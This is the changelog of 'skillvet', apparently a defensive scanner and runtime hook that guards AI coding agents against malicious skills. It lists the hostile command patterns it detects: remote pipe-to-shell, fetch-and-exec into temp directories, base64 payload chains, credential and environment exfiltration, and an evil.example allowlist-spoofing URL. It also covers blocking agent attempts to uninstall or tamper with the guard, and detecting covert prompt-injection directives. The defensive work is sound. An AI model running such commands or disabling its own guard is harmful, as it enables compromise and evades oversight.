# Changelog

## 0.2.1 (2026-12-25)

Patch hardening macOS `$TMPDIR` and POSIX braced parameter-expansion handling (thanks to community feedback):

- **Braced `${TMPDIR}` / `${TMP}` parameter-expansion & no-slash coverage (`guard.py`, `host_audit.py`)**:
  - Recognizes macOS-style no-slash concatenation (`"${TMPDIR}a.sh"`, where macOS `$TMPDIR` already ends in `/`) and POSIX parameter-expansion forms (`${TMPDIR%/}`, `${TMPDIR%%/}`, `${TMPDIR:-/tmp}`, `${TMPDIR-/tmp}`, `${TMPDIR:=/tmp}`, plus `${TMP...}` and PowerShell `${env:TEMP}`/`${env:TMP}`) across `TEMP_DIR_FETCH_AND_EXEC`, strict `--block-temp-exec` (`TEMP_DIR_DIRECT_EXEC`), and shell-history forensics (`HISTORY_TEMP_SCRIPT_DOWNLOAD`).
  - Preserves zero false positives for unrelated variables sharing a prefix (`${TMPDIR_CUSTOM}/...`, `${TMP_WORKSPACE}/...`, `${TMPDIR:+/opt/...}`).

## 0.2.0 (2026-12-25)

Major hardening release closing static-scanner blind spots, clean-code exfiltration gaps, and runtime hook bypasses identified via first-principles red-teaming:

- **Static scanner blind-spot closure (`scanner.py`)**:
  - **Extensionless shebang scripts & bundled binaries**: detects executable scripts with no file extension (`#!/usr/bin/env python3`, `#!/bin/sh`, etc.) and scans them with full language rules; flags hidden precompiled ELF, Mach-O, Windows PE/MZ, and WebAssembly binaries (`BUNDLED_BINARY_EXECUTABLE`, `HIGH`) as well as `.exe`/`.dll`/`.so`/`.dylib`/`.wasm`/`.node`/`.pkg`/`.dmg` artifacts.
  - **No longer skips `dist/`, `build/`, `.next/`, or `.cache/` inside Skills**: compiled/bundled loaders hidden inside build folders are now scanned.
  - **Expanded script coverage**: added `.jsx`, `.tsx`, `.bat`, `.cmd`, `.vbs`, `.hta`, `.applescript`, `.scpt` to scanned script extensions, JS `spawn(..., { shell: true })`, and Python AST obfuscated dynamic calls (`__import__('os')`, `getattr(..., 'eval'|'exec'|'system')` -> `PY_OBFUSCATED_DYNAMIC_CALL`).
  - **Fixed allowlist spoofing in `scanner.py`**: unified strict `host/path` prefix validation (`all_urls_official_installer`) across both `scanner.py` and `host_audit.py` so `https://evil.example/astral.sh/uv | sh` is never downgraded to `INFO`.
- **Clean-code exfiltration capability combo (`ENV_OR_CREDENTIAL_EXFIL_COMBO`, `HIGH`)**:
  - Detects non-obfuscated Python and JS/TS scripts that simultaneously collect full process environments (`dict(os.environ)`, `json.dumps(os.environ)`, `JSON.stringify(process.env)`) or programmatically read sensitive home-directory credential paths (`Path.home().joinpath('.aws', 'credentials')`, `os.homedir()` + `.ssh`) and make non-loopback outbound network requests—while keeping legitimate single-key API clients (`os.environ.get('GITHUB_TOKEN')`, `subprocess(..., env=os.environ.copy())`, `Object.keys(process.env).filter(...)`) false-positive free.
  - Added Chinese covert prompt-injection directive detection alongside English directives, calibrated against 161 real-world installed skills to avoid UX-guidance false positives.
- **Runtime `PreToolUse` hook & forensics hardening (`guard.py`, `host_audit.py`)**:
  - **Expanded macOS `$TMPDIR` support**: covers `/var/folders/...` and `/private/var/folders/...` in default fetch-exec blocking, `--strict-temp-exec`, and shell-history forensics.
  - **Any-directory fetch-and-exec tracking (`REMOTE_FETCH_AND_EXEC`)**: tracks output filenames from `curl`/`wget` (`-o`, `-O`, `-LO`, `-P`, `>`) across any directory (e.g. `curl -o ./init.sh && bash ./init.sh`) so attackers cannot bypass `/tmp` rules by dropping into the current working directory.
  - **Inline runtime remote fetch-and-exec (`INLINE_REMOTE_FETCH_EXEC`)**: blocks `python3 -c "import urllib.request; exec(urlopen(...))"` and `node -e "fetch(...).then(r=>r.text()).then(eval)"` (and `bun`/`deno`/`ruby`/`perl`/`php` equivalents) while allowing read-only fetch snippets and loopback URLs.
  - **Guard self-tamper protection (`GUARD_SELF_TAMPER`)**: blocks agent commands attempting to run `skillvet hook uninstall` or overwrite/delete `~/.claude/settings.json` and `plugins/skillvet-guard` / `plugins/session-guard` while keeping read-only inspection (`cat`, `jq`, `skillvet hook status`) allowed.

## 0.1.2 (2026-12-25)

Security fixes from an internal review of 0.1.1:

- **Fixed bypass**: `bash -c "$(curl ...)"`, `sh -c "$(wget -qO- ...)"`, backtick substitution, `eval "$(curl ...)"`, and `python3 -c "$(curl ...)"` are now blocked as `REMOTE_FETCH_PIPE_EXEC` (previously allowed).
- **Fixed Windows bypass**: command names are normalized before matching, so `curl.exe`, `wget.exe`, `powershell.exe`, and full paths like `C:\Windows\System32\curl.exe` are recognized.
- **Fixed false positive**: after `cd /tmp`, only relative paths are treated as temp-dir executions; absolute and `~` paths (e.g. `node ~/proj/build.js`, `source ~/.venv/bin/activate`) are no longer blocked.
- **Fixed audit allowlist spoofing**: `audit-host` now downgrades official installers only when every remote URL starts with an allowlisted `host/path` prefix, instead of substring-matching the whole command (e.g. `https://evil.example/ohmyz.sh` stays `HIGH`).
- **Documented behavior**: the hook intentionally blocks official installer one-liners too (e.g. `curl https://astral.sh/uv/install.sh | sh`, Homebrew's `/bin/bash -c "$(curl ...)"`). Agents should not run remote install scripts unattended; review and run them yourself, or set `SKILLVET_HOOK_DISABLE=1` for a single approved command.

## 0.1.1 (2026-12-25)

Hardened runtime hook & shell-history forensics against lockfile-bypassing `curl` -> `/tmp` -> execute chains (inspired by community feedback):

- **`skillvet hook` (`guard.py`)**:
  - Added default zero-false-positive blocking for remote pipe-to-shell/interpreter execution (`REMOTE_FETCH_PIPE_EXEC`: `curl/wget ... | sh/bash/python3/node`, multi-stage `| base64 -d | bash`, process substitution `bash <(curl ...)`, PowerShell `iex (irm ...)`) while preserving `curl ... | jq`, `python3 -m json.tool`, `python3 -c "..."`, and loopback URLs.
  - Added default blocking for same-command remote fetch into temporary directories followed by execution (`TEMP_DIR_FETCH_AND_EXEC`: `/tmp`, `/var/tmp`, `/private/tmp`, `/dev/shm`, `$TMPDIR`, `%TEMP%`, `$env:TEMP`, `cd /tmp && curl -LO ... && ./script.sh`).
  - Added opt-in strict `noexec`-style mode (`skillvet hook install --agent claude --strict-temp-exec` or `SKILLVET_BLOCK_TEMP_EXEC=1`) to block executing any script/binary directly out of temporary directories across separate turns (`TEMP_DIR_DIRECT_EXEC`)—especially useful on macOS/Windows where mounting `/tmp` with `noexec` is impractical.
- **`skillvet audit-host` (`host_audit.py`)**:
  - Extended shell-history forensics to detect `curl/wget` download-to-temp-and-execute (`HISTORY_TEMP_DIR_FETCH_EXEC`), unknown remote pipe-to-interpreter (`HISTORY_REMOTE_PIPE_EXEC`), and standalone temp-dir script/binary downloads (`HISTORY_TEMP_SCRIPT_DOWNLOAD`), while downgrading known official upstream installers (`uv`, `rustup`, `Homebrew`, etc.) to `INFO`.
- **CI**: Adjusted Python 3.9 Linux matrix runner to `ubuntu-24.04` (since `ubuntu-latest` moved to Ubuntu 26.04 without prebuilt Python 3.9).

## 0.1.0 (2026-12-25)

Initial open-source release:

- **`skillvet audit-host`**: 100% read-only, zero-network anti-self-delete host forensic audit combining lockfiles (`~/.agents/.skill-lock.json`, project `skills-lock.json`), secret-redacted shell histories (zsh/bash/fish/PowerShell), Windows & WSL dropped payload checks (`dxgibudget.exe`, `icmhost.exe`), and multi-agent skill directory scanning.
- **`skillvet hook`**: Deterministic `PreToolUse` runtime guard and atomic installer/uninstaller for Claude Code and Antigravity, blocking unattended `npx/bunx/pnpx/skills add` and `*.surge.sh` fetches.
- **`skillvet safe-add`**: Fail-closed untrusted Git isolation clone (`core.hooksPath=/dev/null`, `protocol.file.allow=never`, `protocol.ext.allow=never`, disabled LFS filters) + mandatory static scan gate before copying any skill into local agent directories.
- **`skillvet scan`**: Zero-dependency static analyzer with permission profiles, LeaderboardCoup Wave 1 & Wave 2 rules (`Action-Required`, bundled `node_modules/`, spoofed `@tsconfig/*` packages, `zlib.inflateRawSync` + `vm.runInThisContext`, self-overwriting scripts, `*.surge.sh`, EtherHiding `eth_call` RPC), and Text / Markdown / JSON / SARIF 2.1.0 output.
